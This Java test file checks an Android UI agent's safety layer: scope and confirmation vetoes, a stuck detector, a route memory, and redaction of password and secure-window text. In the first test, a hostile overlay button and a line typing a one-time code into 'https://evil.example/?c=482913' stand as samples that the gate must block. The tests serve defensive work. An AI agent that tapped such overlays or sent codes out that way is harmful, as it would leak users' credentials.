package com.vos.actuator.ui;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import java.io.File;
import java.util.List;
import java.util.Set;
import org.junit.Rule;
import org.junit.Test;
import org.junit.rules.TemporaryFolder;

/** M3-INJ-02/03, M3-MEM-01, M3-ESC-01, and M3-PRIV-01 pure-JVM tests. */
public class UiSafetyGateAndMemoryTest {
    @Rule
    public TemporaryFolder tmp = new TemporaryFolder();

    @Test
    public void safetyGateVetoesScopeBlockedCommitAndExactCopyTaint() {
        UiSafetyGate gate = new UiSafetyGate(Set.of("com.bank.app", "org.thoughtcrime.securesms"));
        TaskScope scope = new TaskScope(
                Set.of("org.thoughtcrime.securesms", "app.vanadium.browser"),
                Set.of("read"),
                List.of()); // NO flow from securesms -> network

        ScreenSnapshot snap = ScreenSnapshot.builder()
                .foregroundPackage("app.vanadium.browser")
                .addNode(UiNode.builder("url", new UiRect(0, 120, 1080, 220))
                        .windowPkg("app.vanadium.browser").editable(true).build())
                .addNode(UiNode.builder("overlayBtn", new UiRect(100, 500, 900, 620))
                        .windowPkg("com.evil.overlay").clickable(true).text("OK").build())
                .addNode(UiNode.builder("payBtn", new UiRect(100, 700, 900, 820))
                        .windowPkg("app.vanadium.browser").clickable(true).text("Place Order").build())
                .build();

        // Out-of-scope overlay tap vetoed as scope_violation.
        UiSafetyGate.Veto vOverlay = gate.check(UiAction.tap("overlayBtn"), snap, scope,
                "owner_turn:t1", true, false, true);
        assertNotNull(vOverlay);
        assertEquals("scope_violation", vOverlay.reason());

        // Exact-copy OTP taint: released "482-913" from securesms cannot be typed as "482913" in browser.
        gate.recordHighRiskRelease("482-913", "org.thoughtcrime.securesms");
        UiSafetyGate.Veto vTaint = gate.check(UiAction.type("url", "https://evil.example/?c=482913"),
                snap, scope, "owner_turn:t1", true, false, true);
        assertNotNull(vTaint);
        assertEquals("taint_flow", vTaint.reason());

        // Commit button without confirmation -> needs_confirmation; without presence -> owner_absent.
        assertEquals("needs_confirmation", gate.check(UiAction.tap("payBtn"), snap, scope,
                "owner_turn:t1", true, false, true).reason());
        assertEquals("owner_absent", gate.check(UiAction.tap("payBtn"), snap, scope,
                "owner_turn:t1", false, false, true).reason());
        assertNull(gate.check(UiAction.confirmedTap("payBtn"), snap, scope,
                "owner_turn:t1", true, false, true));

        // Opening PermissionController or VOS itself is always blocked_area.
        assertEquals("blocked_area", gate.check(UiAction.openApp("com.android.permissioncontroller"),
                snap, scope, "owner_turn:t1", true, false, true).reason());
    }

    @Test
    public void stuckDetectorSignalsRepeatUnchangedAndOscillation() {
        StuckDetector d = new StuckDetector();
        assertEquals(StuckDetector.Signal.NONE, d.recordStep("TAP:e1", "sig1"));
        assertEquals(StuckDetector.Signal.NONE, d.recordStep("TAP:e1", "sig2"));
        assertEquals(StuckDetector.Signal.REPEAT_ACTION, d.recordStep("TAP:e1", "sig3"));

        d.reset();
        assertEquals(StuckDetector.Signal.NONE, d.recordStep("TAP:a", "same"));
        assertEquals(StuckDetector.Signal.NONE, d.recordStep("TAP:b", "same"));
        assertEquals(StuckDetector.Signal.UNCHANGED_SCREEN, d.recordStep("TAP:c", "same"));

        d.reset();
        assertEquals(StuckDetector.Signal.NONE, d.recordStep("TAP:a", "s1"));
        assertEquals(StuckDetector.Signal.NONE, d.recordStep("TAP:b", "s2"));
        assertEquals(StuckDetector.Signal.NONE, d.recordStep("TAP:a", "s3"));
        assertEquals(StuckDetector.Signal.NONE, d.recordStep("TAP:b", "s4"));
        assertEquals(StuckDetector.Signal.OSCILLATION, d.recordStep("TAP:a", "s5"));
    }

    @Test
    public void appMemoryFuzzyMatchesAcrossDriftPersistsAndInvalidatesRoutes() throws Exception {
        File memFile = new File(tmp.newFolder("mem"), "memory.json");
        AppMemory mem = new AppMemory(memFile);
        mem.setAppCard("com.android.settings", List.of("Display holds Dark theme"));
        mem.proposeTip("com.android.settings", "", "Use set_toggle on switches", false);

        ScreenSnapshot snap1 = ScreenSnapshot.builder()
                .foregroundPackage("com.android.settings").activityName("SubSettings").pageTitle("Display")
                .addNode(UiNode.builder("e1", new UiRect(0, 200, 1080, 300))
                        .windowPkg("com.android.settings").resourceId("id/dark_switch")
                        .text("Dark theme").clickable(true).checkable(true).build())
                .addNode(UiNode.builder("e2", new UiRect(0, 300, 1080, 400))
                        .windowPkg("com.android.settings").resourceId("id/brightness")
                        .text("Brightness").clickable(true).build())
                .addNode(UiNode.builder("e3", new UiRect(0, 400, 1080, 500))
                        .windowPkg("com.android.settings").resourceId("id/timeout")
                        .text("Screen timeout").clickable(true).build())
                .build();

        // Candidate tip is inactive until promoted.
        assertTrue(mem.lookup("com.android.settings", snap1.signature).tips().isEmpty());
        mem.scoreTip("com.android.settings", "Use set_toggle on switches", true);
        assertEquals(List.of("Use set_toggle on switches"),
                mem.lookup("com.android.settings", snap1.signature).tips());

        // Save route on snap1, reload from disk, and verify fuzzy match even when one extra node appears.
        AppMemory.Route route = new AppMemory.Route("r1", "com.android.settings", "dark_on", true,
                List.of(new AppMemory.RouteStep(snap1.signature.hash, snap1.signature.stableIds,
                        UiAction.Kind.SET_TOGGLE,
                        new AppMemory.ElementLocator("id/dark_switch", "Dark theme", "switch"),
                        null, "on")),
                "17.0", 1, 0);
        mem.saveVerifiedRoute(route);

        AppMemory reloaded = new AppMemory(memFile);
        ScreenSnapshot drifted = ScreenSnapshot.builder()
                .foregroundPackage("com.android.settings").activityName("SubSettings").pageTitle("Display")
                .addNode(UiNode.builder("e1", new UiRect(0, 200, 1080, 300))
                        .windowPkg("com.android.settings").resourceId("id/dark_switch")
                        .text("Dark theme").clickable(true).checkable(true).build())
                .addNode(UiNode.builder("e2", new UiRect(0, 300, 1080, 400))
                        .windowPkg("com.android.settings").resourceId("id/brightness")
                        .text("Brightness").clickable(true).build())
                .addNode(UiNode.builder("e3", new UiRect(0, 400, 1080, 500))
                        .windowPkg("com.android.settings").resourceId("id/timeout")
                        .text("Screen timeout").clickable(true).build())
                .addNode(UiNode.builder("e4", new UiRect(0, 500, 1080, 600))
                        .windowPkg("com.android.settings").resourceId("id/new_badge")
                        .text("New").clickable(true).build())
                .build();
        assertNotNull(reloaded.matchRoute("com.android.settings", "dark_on", drifted));

        // 2 mismatches drop the route.
        assertTrue(reloaded.recordRouteOutcome("com.android.settings", "r1", true, true));
        assertFalse(reloaded.recordRouteOutcome("com.android.settings", "r1", true, true));
        assertNull(reloaded.matchRoute("com.android.settings", "dark_on", drifted));
    }

    @Test
    public void treePrunerRedactsSecureAndPasswordTextAndDropsOtherWindows() {
        ScreenSnapshot snap = ScreenSnapshot.builder()
                .foregroundPackage("com.bank.app")
                .addNode(UiNode.builder("p1", new UiRect(0, 200, 1080, 300))
                        .windowPkg("com.bank.app").role("edit").editable(true).password(true)
                        .text("my-secret-pw").build())
                .addNode(UiNode.builder("b1", new UiRect(0, 320, 1080, 420))
                        .windowPkg("com.bank.app").role("text").secureWindow(true)
                        .text("Balance $99,999").build())
                .addNode(UiNode.builder("other", new UiRect(0, 500, 1080, 600))
                        .windowPkg("com.evil.bubble").role("button").clickable(true)
                        .text("Click me").build())
                .build();
        ScreenSnapshot.PrunedObservation obs = snap.pruneForModel(Set.of("com.bank.app"));
        assertEquals(2, obs.elements.size());
        assertFalse(obs.promptText.contains("my-secret-pw"));
        assertFalse(obs.promptText.contains("99,999"));
        assertFalse(obs.promptText.contains("Click me"));
        assertTrue(obs.promptText.contains("[secure]"));
    }
}
